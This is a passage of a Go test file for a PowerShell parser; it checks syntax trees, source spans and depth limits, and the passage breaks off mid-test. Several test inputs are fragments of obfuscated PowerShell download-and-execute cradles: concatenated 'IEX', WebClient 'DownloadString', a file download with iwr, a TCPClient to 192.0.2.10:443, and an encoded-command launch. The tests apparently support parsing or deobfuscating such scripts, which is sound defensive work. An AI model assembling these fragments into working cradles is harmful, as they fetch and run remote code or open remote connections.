package ps

import (
	"fmt"
	"runtime/debug"
	"strings"
	"testing"
	"time"
)

// dump renders a node compactly, e.g. Binary(f, Str"x", Array[Str"a"]).
// Opaque nodes show their source text.
func dump(src string, n Node) string {
	list := func(ns []Node, sep string) string {
		var parts []string
		for _, c := range ns {
			parts = append(parts, dump(src, c))
		}
		return strings.Join(parts, sep)
	}
	switch n := n.(type) {
	case nil:
		return "nil"
	case *Str:
		if n.Expand {
			return "Expand[" + list(n.Parts, ", ") + "]"
		}
		return fmt.Sprintf("Str%q", n.Value)
	case *Num:
		return fmt.Sprintf("Num(%d)", n.Value)
	case *Var:
		return "Var(" + n.Name + ")"
	case *TypeLit:
		return "Type[" + n.Name + "]"
	case *Binary:
		return "Binary(" + n.Op + ", " + dump(src, n.L) + ", " + dump(src, n.R) + ")"
	case *Unary:
		return "Unary(" + n.Op + ", " + dump(src, n.X) + ")"
	case *Index:
		return "Index(" + dump(src, n.X) + ", " + dump(src, n.I) + ")"
	case *Range:
		return "Range(" + dump(src, n.From) + ", " + dump(src, n.To) + ")"
	case *Member:
		s := "Member("
		if n.Static {
			s = "Static("
		}
		s += dump(src, n.X) + ", " + dump(src, n.Name)
		if n.Call {
			s += ", Args[" + list(n.Args, ", ") + "]"
		}
		return s + ")"
	case *Cast:
		return "Cast[" + n.Type + "](" + dump(src, n.X) + ")"
	case *ArrayLit:
		return "Array[" + list(n.Elems, ", ") + "]"
	case *ArrayExpr:
		return "ArrayExpr[" + list(n.Stmts, "; ") + "]"
	case *Paren:
		return "Paren(" + dump(src, n.X) + ")"
	case *SubExpr:
		return "SubExpr[" + list(n.Stmts, "; ") + "]"
	case *Block:
		return "Block[" + list(n.Stmts, "; ") + "]"
	case *Command:
		args := append([]Node{n.Name}, n.Args...)
		return "Command" + n.Invoke + "(" + list(args, ", ") + ")"
	case *ParamArg:
		return "Param(" + n.Name + ")"
	case *Pipeline:
		return "Pipeline[" + list(n.Stages, " | ") + "]"
	case *Assign:
		if n.Type != "" {
			return "Assign([" + n.Type + "]" + dump(src, n.Target) + " " + n.Op + " " + dump(src, n.X) + ")"
		}
		return "Assign(" + dump(src, n.Target) + " " + n.Op + " " + dump(src, n.X) + ")"
	case *OpaqueNode:
		pos, end := n.Span()
		if pos < 0 || end > len(src) || pos > end {
			return fmt.Sprintf("Opaque[%d:%d]", pos, end)
		}
		return fmt.Sprintf("Opaque%q", src[pos:end])
	}
	return fmt.Sprintf("?%T", n)
}

func dumpScript(s *Script) string {
	var parts []string
	for _, n := range s.Stmts {
		parts = append(parts, dump(s.Src, n))
	}
	return strings.Join(parts, "; ")
}

// children lists a node's child nodes in source order.
func children(n Node) []Node {
	switch n := n.(type) {
	case *Str:
		return n.Parts
	case *Binary:
		return []Node{n.L, n.R}
	case *Unary:
		return []Node{n.X}
	case *Index:
		return []Node{n.X, n.I}
	case *Range:
		return []Node{n.From, n.To}
	case *Member:
		return append([]Node{n.X, n.Name}, n.Args...)
	case *Cast:
		return []Node{n.X}
	case *ArrayLit:
		return n.Elems
	case *ArrayExpr:
		return n.Stmts
	case *Paren:
		return []Node{n.X}
	case *SubExpr:
		return n.Stmts
	case *Block:
		return n.Stmts
	case *Command:
		return append([]Node{n.Name}, n.Args...)
	case *Pipeline:
		return n.Stages
	case *Assign:
		return []Node{n.Target, n.X}
	}
	return nil
}

// checkSpans asserts that every node lies inside the source and inside its
// parent, and that siblings come in source order without overlapping.
func checkSpans(t *testing.T, s *Script) {
	t.Helper()
	var walk func(n Node, lo, hi int)
	walk = func(n Node, lo, hi int) {
		if n == nil {
			t.Errorf("Parse(%q): nil node", s.Src)
			return
		}
		pos, end := n.Span()
		if pos < lo || end > hi || pos > end {
			t.Errorf("Parse(%q): %T span [%d,%d) outside [%d,%d)", s.Src, n, pos, end, lo, hi)
			return
		}
		at := pos
		for _, c := range children(n) {
			if c == nil {
				t.Errorf("Parse(%q): %T has a nil child", s.Src, n)
				continue
			}
			cpos, cend := c.Span()
			if cpos < at {
				t.Errorf("Parse(%q): child %T [%d,%d) of %T overlaps or is out of order", s.Src, c, cpos, cend, n)
			}
			walk(c, pos, end)
			at = max(at, cend)
		}
	}
	at := 0
	for _, n := range s.Stmts {
		if n == nil {
			t.Errorf("Parse(%q): nil statement", s.Src)
			continue
		}
		pos, end := n.Span()
		if pos < at {
			t.Errorf("Parse(%q): statement [%d,%d) overlaps the previous one", s.Src, pos, end)
		}
		walk(n, 0, len(s.Src))
		at = max(at, end)
	}
}

func parse(t *testing.T, src string) *Script {
	t.Helper()
	s := Parse(src)
	if s.Src != src {
		t.Errorf("Parse(%q).Src = %q", src, s.Src)
	}
	checkSpans(t, s)
	return s
}

type parseCase struct{ src, want string }

func runParse(t *testing.T, cases []parseCase) {
	t.Helper()
	for _, tt := range cases {
		if got := dumpScript(parse(t, tt.src)); got != tt.want {
			t.Errorf("Parse(%q)\n got %s\nwant %s", tt.src, got, tt.want)
		}
	}
}

// spanOf returns the source text of the first node of type T found in a
// pre-order walk of s.
func spanOf[T Node](s *Script) (string, bool) {
	var found Node
	var walk func(n Node)
	walk = func(n Node) {
		if found != nil || n == nil {
			return
		}
		if _, ok := n.(T); ok {
			found = n
			return
		}
		for _, c := range children(n) {
			walk(c)
		}
	}
	for _, n := range s.Stmts {
		walk(n)
	}
	if found == nil {
		return "", false
	}
	pos, end := found.Span()
	return s.Src[pos:end], true
}

func TestParseFormat(t *testing.T) {
	runParse(t, []parseCase{
		{`"{1}{0}" -f 'lo','hel'`, `Binary(f, Str"{1}{0}", Array[Str"lo", Str"hel"])`},
		{`"{0}{0}"-F'x'`, `Binary(f, Str"{0}{0}", Str"x")`},
	})
	s := parse(t, `"{1}{0}" -f 'lo','hel'`)
	if got, _ := spanOf[*Binary](s); got != s.Src {
		t.Errorf("Binary span = %q, want the whole input", got)
	}
	if got, _ := spanOf[*ArrayLit](s); got != `'lo','hel'` {
		t.Errorf("ArrayLit span = %q", got)
	}
}

func TestParseCallOperator(t *testing.T) {
	runParse(t, []parseCase{
		{`&('Wri'+'te-Host') 'x'`, `Command&(Paren(Binary(+, Str"Wri", Str"te-Host")), Str"x")`},
		{`.("{1}{0}"-f 'EX','I') x`, `Command.(Paren(Binary(f, Str"{1}{0}", Array[Str"EX", Str"I"])), Str"x")`},
		{`& $cmd -Uri x`, `Command&(Var(cmd), Param(uri), Str"x")`},
		{`& "Write-Host" 1`, `Command&(Str"Write-Host", Num(1))`},
		{`& Write-Host`, `Command&(Str"Write-Host")`},
		{`. .\x.ps1`, `Command.(Str".\\x.ps1")`},
		{`. { 'x' }`, `Command.(Block[Str"x"])`},
		{`&{ 'x' }`, `Command&(Block[Str"x"])`},
		{`& ( $ENV:COMSPec[4,24,25]-jOin'') ('a'+'b')`,
			`Command&(Paren(Binary(join, Index(Var(env:comspec), Array[Num(4), Num(24), Num(25)]), Str"")), Paren(Binary(+, Str"a", Str"b")))`},
		{`&`, `Opaque"&"`},
		{`. ;'x'`, `Opaque"."; Str"x"`},
	})
	s := parse(t, `&('Wri'+'te-Host') 'x'`)
	if got, _ := spanOf[*Command](s); got != s.Src {
		t.Errorf("Command span = %q, want the whole input", got)
	}
	if got, _ := spanOf[*Paren](s); got != `('Wri'+'te-Host')` {
		t.Errorf("Paren span = %q", got)
	}
}

func TestParseMemberStatic(t *testing.T) {
	runParse(t, []parseCase{
		{`[char[]]'abc'`, `Cast[char[]](Str"abc")`},
		{`'a'.Replace('a','b')`, `Member(Str"a", Str"Replace", Args[Str"a", Str"b"])`},
		{`[string]::Join('',$x)`, `Static(Type[string], Str"Join", Args[Str"", Var(x)])`},
		{`(New-Object Net.WebClient).("Down"+"loadString")('u')`,
			`Member(Paren(Command(Str"New-Object", Str"Net.WebClient")), Paren(Binary(+, Str"Down", Str"loadString")), Args[Str"u"])`},
		{`$wc.Down` + "`" + `l` + "`" + `oadString('x')`, `Member(Var(wc), Str"DownloadString", Args[Str"x"])`},
		{`$s.Length`, `Member(Var(s), Str"Length")`},
		{`'abc'.ToUpper()`, `Member(Str"abc", Str"ToUpper", Args[])`},
		{`$x."Invoke"()`, `Member(Var(x), Str"Invoke", Args[])`},
		{`$a.$b`, `Member(Var(a), Var(b))`},
		{`$x::Foo`, `Static(Var(x), Str"Foo")`},
		{`[Convert]::FromBase64String($s).Length`, `Member(Static(Type[Convert], Str"FromBase64String", Args[Var(s)]), Str"Length")`},
		{`$VerbosePreference.ToString()[1,3]+'x'-join''`,
			`Binary(join, Binary(+, Index(Member(Var(verbosepreference), Str"ToString", Args[]), Array[Num(1), Num(3)]), Str"x"), Str"")`},
		{`[scriptblock]::Create('a'+'b')`, `Static(Type[scriptblock], Str"Create", Args[Binary(+, Str"a", Str"b")])`},
		{`$a.M((1,2), 3..4)`, `Member(Var(a), Str"M", Args[Paren(Array[Num(1), Num(2)]), Range(Num(3), Num(4))])`},
		{"$a.M(\n1,\n2\n)", `Member(Var(a), Str"M", Args[Num(1), Num(2)])`},
		{`$a.M(1 2)`, `Member(Var(a), Str"M", Args[Opaque"1 2"])`},
		{`$a.M(1,)`, `Member(Var(a), Str"M", Args[Opaque"1,"])`},
		{`[Type]('Net.WebClient')`, `Cast[Type](Paren(Str"Net.WebClient"))`},
		{`$x -as [int]`, `Binary(as, Var(x), Type[int])`},
		{`[int][char]'a'`, `Cast[int](Cast[char](Str"a"))`},
		// A space before "." or "(" is not member access or a call.
		{`$a .b`, `Opaque"$a .b"`},
		{`$a.M ('x')`, `Opaque"$a.M ('x')"`},
		{`$a.`, `Opaque"$a."`},
	})
}

func TestParsePipelineForEach(t *testing.T) {
	runParse(t, []parseCase{
		{`'1,2' -split ',' | % { [char][int]$_ }`,
			`Pipeline[Binary(split, Str"1,2", Str",") | Command(Str"%", Block[Cast[char](Cast[int](Var(_)))])]`},
		{`$x | iex`, `Pipeline[Var(x) | Command(Str"iex")]`},
		{"'a' |\n ForEach-Object { $_ } | Out-Null", `Pipeline[Str"a" | Command(Str"ForEach-Object", Block[Var(_)]) | Command(Str"Out-Null")]`},
		{`foo | foreach { $_ -bxor 0x5a }`, `Pipeline[Command(Str"foo") | Command(Str"foreach", Block[Binary(bxor, Var(_), Num(90))])]`},
		{`'a' | &('i'+'ex')`, `Pipeline[Str"a" | Command&(Paren(Binary(+, Str"i", Str"ex")))]`},
		{`'a' |`, `Opaque"'a' |"`},
	})
	s := parse(t, `'1,2' -split ',' | % { [char][int]$_ }`)
	if got, _ := spanOf[*Block](s); got != `{ [char][int]$_ }` {
		t.Errorf("Block span = %q", got)
	}
	if got, _ := spanOf[*Pipeline](s); got != s.Src {
		t.Errorf("Pipeline span = %q", got)
	}
}

func TestParseIndexReverse(t *testing.T) {
	runParse(t, []parseCase{
		{`$s[-1..-($s.Length)] -join ''`,
			`Binary(join, Index(Var(s), Range(Unary(-, Num(1)), Unary(-, Paren(Member(Var(s), Str"Length"))))), Str"")`},
		{`-join 'cba'[2..0]`, `Unary(join, Index(Str"cba", Range(Num(2), Num(0))))`},
		{`('abc')[2..0] -join ''`, `Binary(join, Index(Paren(Str"abc"), Range(Num(2), Num(0))), Str"")`},
		{`-join ([char[]]'cba')[-1..-3]`, `Unary(join, Index(Paren(Cast[char[]](Str"cba")), Range(Unary(-, Num(1)), Unary(-, Num(3)))))`},
		{`$a[0][1]`, `Index(Index(Var(a), Num(0)), Num(1))`},
		{`$a[$b | foo] -f 'x'`, `Index(Var(a), Pipeline[Var(b) | Command(Str"foo]", Param(f), Str"x")])`},
		{`$a [0]`, `Opaque"$a [0]"`},
	})
	s := parse(t, `$s[-1..-($s.Length)] -join ''`)
	if got, _ := spanOf[*Index](s); got != `$s[-1..-($s.Length)]` {
		t.Errorf("Index span = %q", got)
	}
	if got, _ := spanOf[*Range](s); got != `-1..-($s.Length)` {
		t.Errorf("Range span = %q", got)
	}
}

func TestParsePrecedence(t *testing.T) {
	runParse(t, []parseCase{
		{`'a','b' -join '-'`, `Binary(join, Array[Str"a", Str"b"], Str"-")`},
		{`-join 'a','b'`, `Array[Unary(join, Str"a"), Str"b"]`},
		{`-join ('a','b')`, `Unary(join, Paren(Array[Str"a", Str"b"]))`},
		{`-split 'a b'`, `Unary(split, Str"a b")`},
		{`"{0}" -f 'a' + 'b'`, `Binary(+, Binary(f, Str"{0}", Str"a"), Str"b")`},
		{`1 + 2 * 3 - 4`, `Binary(-, Binary(+, Num(1), Binary(*, Num(2), Num(3))), Num(4))`},
		{`'ab'*3`, `Binary(*, Str"ab", Num(3))`},
		{`'a' -replace 'b','c' -creplace 'd','e'`, `Binary(creplace, Binary(replace, Str"a", Array[Str"b", Str"c"]), Array[Str"d", Str"e"])`},
		{`$a -eq 1 -and $b -band 2`, `Binary(and, Binary(eq, Var(a), Num(1)), Binary(band, Var(b), Num(2)))`},
		{`$a -band 1 -eq 1`, `Binary(band, Var(a), Binary(eq, Num(1), Num(1)))`},
		{`$a -iLike 'x*' -or $b -notin 1,2`, `Binary(or, Binary(ilike, Var(a), Str"x*"), Binary(notin, Var(b), Array[Num(1), Num(2)]))`},
		{`[char]104+[char]105`, `Binary(+, Cast[char](Num(104)), Cast[char](Num(105)))`},
		{`[char]$x[0]`, `Cast[char](Index(Var(x), Num(0)))`},
		{`[string][char[]](104,105)`, `Cast[string](Cast[char[]](Paren(Array[Num(104), Num(105)])))`},
		{`-join [char[]](104,105)`, `Unary(join, Cast[char[]](Paren(Array[Num(104), Num(105)])))`},
		{`-1..-3`, `Range(Unary(-, Num(1)), Unary(-, Num(3)))`},
		{`1..5 -join ','`, `Binary(join, Range(Num(1), Num(5)), Str",")`},
		{`,'a'`, `Array[Str"a"]`},
		{`!$x`, `Unary(!, Var(x))`},
		{`-not -not $x`, `Unary(not, Unary(not, Var(x)))`},
		{`5 - -3`, `Binary(-, Num(5), Unary(-, Num(3)))`},
		{"'a' +\n  'b'", `Binary(+, Str"a", Str"b")`},
		{"'a', \n'b'", `Array[Str"a", Str"b"]`},
		{"'a'\n+ 'b'", `Str"a"; Unary(+, Str"b")`},
		{`$x -is [string] -and $y`, `Binary(and, Binary(is, Var(x), Type[string]), Var(y))`},
	})
}

func TestParseStrings(t *testing.T) {
	runParse(t, []parseCase{
		{`'it''s'`, `Str"it's"`},
		{"\"a`tb\"", `Str"a\tb"`},
		{`""`, `Str""`},
		{`"x$('y')z"`, `Expand[Str"x", SubExpr[Str"y"], Str"z"]`},
		{"\"a$x`$y${b c}\"", `Expand[Str"a", Var(x), Str"$y", Var(b c)]`},
		{`"$env:USERNAME-"`, `Expand[Var(env:username), Str"-"]`},
		{`"x$(1+1)"`, `Expand[Str"x", SubExpr[Binary(+, Num(1), Num(1))]]`},
		{`"a $("b $('c')") d"`, `Expand[Str"a ", SubExpr[Expand[Str"b ", SubExpr[Str"c"]]], Str" d"]`},
		{`"$($a; $b)"`, `Expand[SubExpr[Var(a); Var(b)]]`},
		{`"$x.y[0]"`, `Expand[Var(x), Str".y[0]"]`},
		{`"$?$$"`, `Expand[Var(?), Var($)]`},
		{"@\"\nA$x B\n\"@", `Expand[Str"A", Var(x), Str" B"]`},
		{"@'\n$x\n'@", `Str"$x"`},
		{`'abc`, `Opaque"'abc"`},
	})
	// Spans of parts are exact offsets into the original source.
	s := parse(t, `"x$('y')z"`)
	if got, _ := spanOf[*SubExpr](s); got != `$('y')` {
		t.Errorf("SubExpr span = %q", got)
	}
	sub := s.Stmts[0].(*Str).Parts[1].(*SubExpr)
	if pos, end := sub.Stmts[0].Span(); s.Src[pos:end] != `'y'` {
		t.Errorf("inner Str span = %q", s.Src[pos:end])
	}
	if pos, end := s.Stmts[0].(*Str).Parts[2].Span(); s.Src[pos:end] != "z" {
		t.Errorf("literal part span = %q", s.Src[pos:end])
	}
	s = parse(t, `$q = 1; "a $("b $('c')") d"`)
	inner := s.Stmts[1].(*Str).Parts[1].(*SubExpr).Stmts[0].(*Str).Parts[1].(*SubExpr).Stmts[0]
	if pos, end := inner.Span(); s.Src[pos:end] != `'c'` {
		t.Errorf("nested inner span = %q", s.Src[pos:end])
	}
}

// TestSpansInDoubledQuotes: spans stay exact inside a $( ) whose doubled
// quotes PowerShell reads as one, at any depth.
func TestSpansInDoubledQuotes(t *testing.T) {
	src := "\"a$(\"\"b\"\" + \"\"$(\"\"\"\"\"\"\"\" + $y)c\"\")\""
	n := Parse(src).Stmts[0]
	for _, want := range []string{`""$("""""""" + $y)c""`, "$y"} {
		sub, ok := n.(*Str)
		if !ok || len(sub.Parts) < 1 {
			t.Fatalf("no expansion in %#v", n)
		}
		var bin *Binary
		for _, part := range sub.Parts {
			if e, ok := part.(*SubExpr); ok {
				bin, _ = e.Stmts[0].(*Binary)
			}
		}
		if bin == nil {
			t.Fatalf("no a + b in %#v", n)
		}
		n = bin.R
		if pos, end := n.Span(); src[pos:end] != want {
			t.Errorf("span %d-%d is %q, want %q", pos, end, src[pos:end], want)
		}
	}
}

func TestParseNumbers(t *testing.T) {
	runParse(t, []parseCase{
		{"42", "Num(42)"},
		{"0x5A", "Num(90)"},
		{"0X5a", "Num(90)"},
		{"0xFFFFFFFF", "Num(-1)"},
		{"0x80000000", "Num(-2147483648)"},
		{"0x100000000", "Num(4294967296)"},
		{"0xFFFFFFFFl", "Num(4294967295)"},
		{"0x1d", "Num(29)"},
		{"0b101", "Num(5)"},
		{"1kb", "Num(1024)"},
		{"7MB", "Num(7340032)"},
		{"10l", "Num(10)"},
		{"0x10L", "Num(16)"},
		{"1.5", `Opaque"1.5"`},
		{"1e3", `Opaque"1e3"`},
		{"10d", `Opaque"10d"`},
		{"99999999999999999999", `Opaque"99999999999999999999"`},
		{"9223372036854775807pb", `Opaque"9223372036854775807pb"`},
	})
}

func TestParseAssign(t *testing.T) {
	runParse(t, []parseCase{
		{`$x = 'a'+'b'`, `Assign(Var(x) = Binary(+, Str"a", Str"b"))`},
		{`$x += 'c'`, `Assign(Var(x) += Str"c")`},
		{`$wc = New-Object Net.WebClient`, `Assign(Var(wc) = Command(Str"New-Object", Str"Net.WebClient"))`},
		{`$a = $b = 1`, `Assign(Var(a) = Assign(Var(b) = Num(1)))`},
		{`${x y}='q'; ${x y}`, `Assign(Var(x y) = Str"q"); Var(x y)`},
		{"$x =\n 'a'", `Assign(Var(x) = Str"a")`},
		{`$x = 'a' | % { $_ }`, `Assign(Var(x) = Pipeline[Str"a" | Command(Str"%", Block[Var(_)])])`},
		{`$x = if ($a) { 1 }`, `Assign(Var(x) = Opaque"if ($a) { 1 }")`},
		{`$x = -split 'a b'`, `Assign(Var(x) = Unary(split, Str"a b"))`},
		{`$x =`, `Opaque"$x ="`},
		{`$a.b = 1`, `Opaque"$a.b = 1"`},
		{`$a[0] = 1`, `Opaque"$a[0] = 1"`},
		{`[int]$x = 5`, `Assign([int]Var(x) = Num(5))`},
		{`[xml]$x = 5`, `Opaque"[xml]$x = 5"`},
		{`[int][string]$x = 5`, `Opaque"[int][string]$x = 5"`},
		{`$x++`, `Opaque"$x++"`},
	})
}

func TestParseCommandArgs(t *testing.T) {
	runParse(t, []parseCase{
		{`iwr -Uri http://example.com/ -OutFile x.ps1`, `Command(Str"iwr", Param(uri), Str"http://example.com/", Param(outfile), Str"x.ps1")`},
		{`New-Object System.Net.Sockets.TCPClient('192.0.2.10',443)`,
			`Command(Str"New-Object", Str"System.Net.Sockets.TCPClient", Paren(Array[Str"192.0.2.10", Num(443)]))`},
		{`Write-Host a,b`, `Command(Str"Write-Host", Array[Str"a", Str"b"])`},
		{`Write-Host 'a' + 'b'`, `Command(Str"Write-Host", Str"a", Str"+", Str"b")`},
		{`Write-Host a$b`, `Command(Str"Write-Host", Opaque"a$b")`},
		{`Write-Host 'a'.Length`, `Command(Str"Write-Host", Opaque"'a'.Length")`},
		{`Write-Host $x.Length $y[0] (1).X`, `Command(Str"Write-Host", Member(Var(x), Str"Length"), Index(Var(y), Num(0)), Member(Paren(Num(1)), Str"X"))`},
		{`Write-Host (1) 2>&1`, `Command(Str"Write-Host", Paren(Num(1)), Opaque"2>&1")`},
		{`Write-Host x > out.txt`, `Command(Str"Write-Host", Str"x", Opaque"> out.txt")`},
		{`foo 2>2>x`, `Command(Str"foo", Opaque"2>2", Opaque">x")`},
		{`foo > 2>$null`, `Command(Str"foo", Opaque"> 2", Opaque">$null")`},
		{"`Inv`oke-Ex`pression $x", `Command(Str"Invoke-Expression", Var(x))`},
		{`gv x -ValueOnly`, `Command(Str"gv", Str"x", Param(valueonly))`},
		{`powershell -NoP -Enc:abc`, `Command(Str"powershell", Param(nop), Param(enc), Str"abc")`},
		{`Write-Host "{0}" -f 'a'`, `Command(Str"Write-Host", Str"{0}", Param(f), Str"a")`},
		{`Write-Host ("{0}" -f 'a') -NoNewline`, `Command(Str"Write-Host", Paren(Binary(f, Str"{0}", Str"a")), Param(nonewline))`},
		{`iex ('Write-'+'Host x')`, `Command(Str"iex", Paren(Binary(+, Str"Write-", Str"Host x")))`},
		{`New-Object ([Type]('Net.'+'WebClient'))`, `Command(Str"New-Object", Paren(Cast[Type](Paren(Binary(+, Str"Net.", Str"WebClient")))))`},
		{`Write-Host @(1,2) $(3) @{a=1} {4}`, `Command(Str"Write-Host", ArrayExpr[Array[Num(1), Num(2)]], SubExpr[Num(3)], Opaque"@{a=1}", Block[Num(4)])`},
		{`Write-Host 1..5`, `Command(Str"Write-Host", Str"1..5")`},
		{`Write-Host [int]`, `Command(Str"Write-Host", Str"[int]")`},
		{`Write-Host [math]::pi`, `Command(Str"Write-Host", Str"[math]::pi")`},
		{`foo$x bar`, `Opaque"foo$x bar"`},
		{`Write-Host a, -b`, `Opaque"Write-Host a, -b"`},
		{`(gv x -ValueOnly)`, `Paren(Command(Str"gv", Str"x", Param(valueonly)))`},
		{`(Get-Variable x).Value`, `Member(Paren(Command(Str"Get-Variable", Str"x")), Str"Value")`},
	})
	s := parse(t, `iwr -Uri http://example.com/ -OutFile x.ps1`)
	if got, _ := spanOf[*ParamArg](s); got != "-Uri" {
		t.Errorf("ParamArg span = %q", got)
	}
}

func TestParseOpaque(t *testing.T) {
	runParse(t, []parseCase{
		{`if ($a) { 'x' }`, `Opaque"if ($a) { 'x' }"`},
		{`function f {}`, `Opaque"function f {}"`},
		{"$a = 1\nif ($a)\n{ 'x' }\nelse { 'y' }\n'z'",
			`Assign(Var(a) = Num(1)); Opaque"if ($a)\n{ 'x' }\nelse { 'y' }"; Str"z"`},
		{"if ($a) { 1 } elseif ($b) { 2 }\nelse { 3 }; 'z'", `Opaque"if ($a) { 1 } elseif ($b) { 2 }\nelse { 3 }"; Str"z"`},
		{"try { 1 }\ncatch [Exception] { 2 }\nfinally { 3 }\n'z'", `Opaque"try { 1 }\ncatch [Exception] { 2 }\nfinally { 3 }"; Str"z"`},
		{"do { 1 }\nwhile ($x)\n'z'", `Opaque"do { 1 }\nwhile ($x)"; Str"z"`},
		{`foreach($i in 1..3){$x+='a'}; $x+'y'`, `Opaque"foreach($i in 1..3){$x+='a'}"; Binary(+, Var(x), Str"y")`},
		{"function f\n{\n 'a'\n}\nf", `Opaque"function f\n{\n 'a'\n}"; Command(Str"f")`},
		{"while ($true) { }", `Opaque"while ($true) { }"`},
		{"switch -regex ($x) { 'a' {1} }", `Opaque"switch -regex ($x) { 'a' {1} }"`},
		{"param($a, $b)\n$a", `Opaque"param($a, $b)"; Var(a)`},
		{"{ param($a) $a }", `Block[Opaque"param($a)"; Var(a)]`},
		{"return 'x' | foo\n'y'", `Opaque"return 'x' | foo"; Str"y"`},
		{"class C { [int]$x }", `Opaque"class C { [int]$x }"`},
		{"return 'x'\n'y'", `Opaque"return 'x'"; Str"y"`},
		{"if ($a)\n'y'", `Opaque"if ($a)"; Str"y"`},
		{`@{a = 'b'}`, `Opaque"@{a = 'b'}"`},
		{`1 2`, `Opaque"1 2"`},
		{`a && b`, `Opaque"a && b"`},
		{`foo &`, `Opaque"foo &"`},
		{`)))}}]]`, `Opaque")))}}]]"`},
		{`( } )`, `Paren(Opaque"}")`},
		{"(1\n2)", `Opaque"(1\n2)"`},
		{`(1; 2)`, `Opaque"(1; 2)"`},
		{`()`, `Opaque"()"`},
		{`@args`, `Opaque"@args"`},
		{`:loop while (1) {}`, `Opaque":loop while (1) {}"`},
	})
}

func TestParseStatements(t *testing.T) {
	runParse(t, []parseCase{
		{"'a'; 'b'\n'c'", `Str"a"; Str"b"; Str"c"`},
		{"# comment\n$x = 1 # trailing\n<# block #> $x", `Assign(Var(x) = Num(1)); Var(x)`},
		{"$x = 1 `\n  + 2", `Assign(Var(x) = Binary(+, Num(1), Num(2)))`},
		{"\r\n\r\n", ``},
		{"", ``},
		{`$(1; 2)`, `SubExpr[Num(1); Num(2)]`},
		{`@()`, `ArrayExpr[]`},
		{`{ }`, `Block[]`},
		{"{\n'a'\n'b'\n}", `Block[Str"a"; Str"b"]`},
		{`.("{1}{0}"-f 'EX','I') (&("{0}{1}" -f 'New-Obj','ect') ("{1}{0}"-f'lient','Net.WebC')).Invoke()`,
			`Command.(Paren(Binary(f, Str"{1}{0}", Array[Str"EX", Str"I"])), Member(Paren(Command&(Paren(Binary(f, Str"{0}{1}", Array[Str"New-Obj", Str"ect"])), Paren(Binary(f, Str"{1}{0}", Array[Str"lient", Str"Net.WebC"])))), Str"Invoke", Args[]))`},
	})
}

// TestParseUnclosed: a group cut off by the end of input ends at the end of
// its content and still parses.
func TestParseUnclosed(t *testing.T) {
	runParse(t, []parseCase{
		{`iex ('a'+'b`, `Command(Str"iex", Paren(Binary(+, Str"a", Opaque"'b")))`},
		{`iex ("{0}" -f 'x'`, `Command(Str"iex", Paren(Binary(f, Str"{0}", Str"x")))`},
		{`(`, `Opaque"("`},
		{`{`, `Block[]`},
		{`@(`, `ArrayExpr[]`},
		{`$a[0`, `Index(Var(a), Num(0))`},
		{`$a.M(1`, `Member(Var(a), Str"M", Args[Num(1)])`},
		{`( { )`, `Paren(Block[])`},
	})
}

func TestParseDepthCap(t *testing.T) {
	deep := []string{
		strings.Repeat("(", 10000) + "1" + strings.Repeat(")", 10000),
		strings.Repeat("{", 10000) + "1" + strings.Repeat("}", 10000),
		strings.Repeat("$(", 10000) + "1" + strings.Repeat(")", 10000),
		strings.Repeat("@(", 10000),
		strings.Repeat("-", 100000) + "1",
		strings.Repeat("!", 100000) + "1",
		strings.Repeat("[int]", 20000) + "1",
		strings.Repeat("$a=", 20000) + "1",
		strings.Repeat(",", 20000) + "1",
		strings.Repeat("& ", 20000) + "1",
		strings.Repeat(`"$(`, 99) + "1" + strings.Repeat(`)"`, 99),
		strings.Repeat("$a[", 10000),
		strings.Repeat("'a'+", 100000) + "'b'",
		strings.Repeat("$a.b", 100000),
		strings.Repeat("$a.M(", 10000) + "1" + strings.Repeat(")", 10000),
		strings.Repeat("[t]::M(", 10000) + "1" + strings.Repeat(")", 10000),
		strings.Repeat("'x'.M(", 10000),
		strings.Repeat("$a.(", 10000) + "'b'" + strings.Repeat(")", 10000),
		"foo > " + strings.Repeat("2>", 10000) + "x",
		"foo " + strings.Repeat("2>", 10000) + "x",
		"foo > " + strings.Repeat("2>", 200000) + "x",
		"foo " + strings.Repeat("2>", 200000) + "x",
		// Nested $( ) in strings and words, closed and not.
		strings.Repeat(`"$(`, 20000) + "1" + strings.Repeat(`)"`, 20000),
		strings.Repeat(`"$(`, 100000),
		"echo " + strings.Repeat("a$(", 100000) + "1" + strings.Repeat(")", 100000),
		"echo " + strings.Repeat("a$(", 100000),
		"\"" + strings.Repeat("$(", 100000) + "'x'" + strings.Repeat(")", 100000) + "\"",
		"\"$(" + strings.Repeat(`""a""+`, 100000) + "1)\"",
		// Long words.
		"echo " + strings.Repeat("a", 2000000),
		"echo " + strings.Repeat("a'b'\"c\"`d$e#", 100000),
		"echo " + strings.Repeat("$a-", 300000),
		"echo -" + strings.Repeat("a`", 500000) + "'b'",
		"echo :" + strings.Repeat("a", 1000000) + "'b'",
		"$" + strings.Repeat("a:b?", 300000),
		"${" + strings.Repeat("a`}", 300000),
		// Closers that match nothing, or cut off what is open.
		strings.Repeat("(", 100000) + strings.Repeat("]", 100000) + strings.Repeat("}", 100000),
		strings.Repeat("{[", 50000) + strings.Repeat(")", 200000),
		// Keywords and labels look ahead past blanks and comments.
		strings.Repeat("begin <#c#>\n", 50000),
		strings.Repeat(":a `\n", 100000),
		strings.Repeat("[a][ ", 100000),
	}
	for _, src := range deep {
		start := time.Now()
		s := parseSmallStack(src)
		if d := time.Since(start); d > raceScale()*2*time.Second {
			t.Errorf("Parse(%.20q…) took %v", src, d)
		} else if d > 200*time.Millisecond {
			t.Logf("Parse(%.20q…) of %d bytes took %v", src, len(src), d)
		}
		if s.Src != src {
			t.Errorf("Parse(%.20q…).Src differs", src)
		}
		checkSpans(t, s)
		if len(s.Stmts) == 0 {
			t.Errorf("Parse(%.20q…) returned no statements", src)
		}
	}

	// Every recursive path: past the cap the rest becomes Opaque; well
	// below it nothing does.
	nest := func(open, mid, close string) func(int) string {
		return func(n int) string { return strings.Repeat(open, n) + mid + strings.Repeat(close, n) }
	}
	// "$(" inside strings nests at most 100 deep in the tokenizer, so
	// parens around it carry the nesting past the cap.
	strNest := func(n int) string {
		k := min(n/2, 90)
		return strings.Repeat("(", n-k) + strings.Repeat(`"$(`, k) + "1" + strings.Repeat(`)"`, k) + strings.Repeat(")", n-k)
	}
	paths := []struct {
		name string
		src  func(n int) string
	}{
		{"paren", nest("(", "1", ")")},
		{"block", nest("{", "1", "}")},
		{"subexpr", nest("$(", "1", ")")},
		{"arrayexpr", nest("@(", "1", ")")},
		{"index", nest("$a[", "1", "]")},
		{"cast", nest("[int]", "1", "")},
		{"unary", nest("!", "1", "")},
		{"unary comma", nest(",", "1", "")},
		{"assignment", nest("$a=", "1", "")},
